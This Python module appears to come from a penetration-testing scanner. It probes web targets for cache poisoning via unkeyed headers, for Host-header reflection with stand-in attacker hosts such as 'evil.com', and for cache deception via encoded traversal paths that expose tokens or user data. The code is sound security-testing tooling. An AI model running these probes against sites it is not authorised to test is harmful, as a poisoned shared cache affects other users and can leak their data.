#!/usr/bin/env python3
"""cache_poison.py - Canary + Host-header + cache-deception probes"""
import uuid, requests

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report
requests.packages.urllib3.disable_warnings()
FINDINGS = []

def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "cache_poison", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:180]}")

UNKEYED_HEADERS = ["X-Forwarded-Host", "X-Forwarded-Scheme", "X-Host",
                   "X-Original-URL", "X-Rewrite-URL", "Forwarded"]
HOST_PAYLOADS = ["evil.com", "attacker.example", "127.0.0.1", "localhost"]
DECEPTION_PATHS = ["/account/..%2fstatic/app.js",
                   "/profile/..%2fstatic/style.css",
                   "/api/user/..%2fstatic/logo.png"]

def _session():
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    return s

def canary_sweep(url, session):
    for header in UNKEYED_HEADERS:
        canary = f"cp-{uuid.uuid4().hex[:10]}"
        try:
            r1 = session.get(url, headers={header: f"{canary}.evil.test"},
                             verify=False, timeout=8)
            if canary not in r1.text:
                continue
            r2 = session.get(url, verify=False, timeout=8)
            if canary in r2.text:
                finding("CRITICAL", f"Cache poisoning via {header}", url,
                        f"canary {canary} served on clean follow-up", r2.text[:300])
        except Exception:
            pass

def host_header_poisoning(url, session):
    for header in ("X-Forwarded-Host", "X-Host", "Host"):
        for payload in HOST_PAYLOADS:
            try:
                r = session.get(url, headers={header: payload}, verify=False, timeout=8)
                if f"://{payload}" in r.text:
                    finding("HIGH", f"Host-header reflection: {header}", url,
                            f"{header}: {payload}", r.text[:300])
                    break
            except Exception:
                pass

def cache_deception(url, session):
    base = url.rstrip("/")
    for path in DECEPTION_PATHS:
        u = base + path
        try:
            r = session.get(u, verify=False, timeout=8)
            ct = r.headers.get("Content-Type", "")
            cache = r.headers.get("X-Cache", r.headers.get("CF-Cache-Status", ""))
            body = r.text
            if any(x in ct for x in ("javascript", "css")) and \
               any(x in body for x in ('"email"', '"token"', '"user"', "apiKey")):
                finding("HIGH", "Cache deception: sensitive body served as static",
                        u, f"Content-Type: {ct} | Cache: {cache}", body[:300])
            elif cache and "HIT" in cache.upper() and ".js" in path:
                finding("MEDIUM", "Potential cache deception (HIT on traversal)",
                        u, f"Cache: {cache}", "")
        except Exception:
            pass

def run(targets, auth_token=None, **_):
    session = _session()
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"
    for url in targets:
        ok, reason = probe_reachable(session, url)
        if not ok:
            unreachable_report(__name__, url, reason)
            continue

        print(f"\033[1;35m[*] Cache poison → {url}\033[0m")
        canary_sweep(url, session)
        host_header_poisoning(url, session)
        cache_deception(url, session)
    return FINDINGS
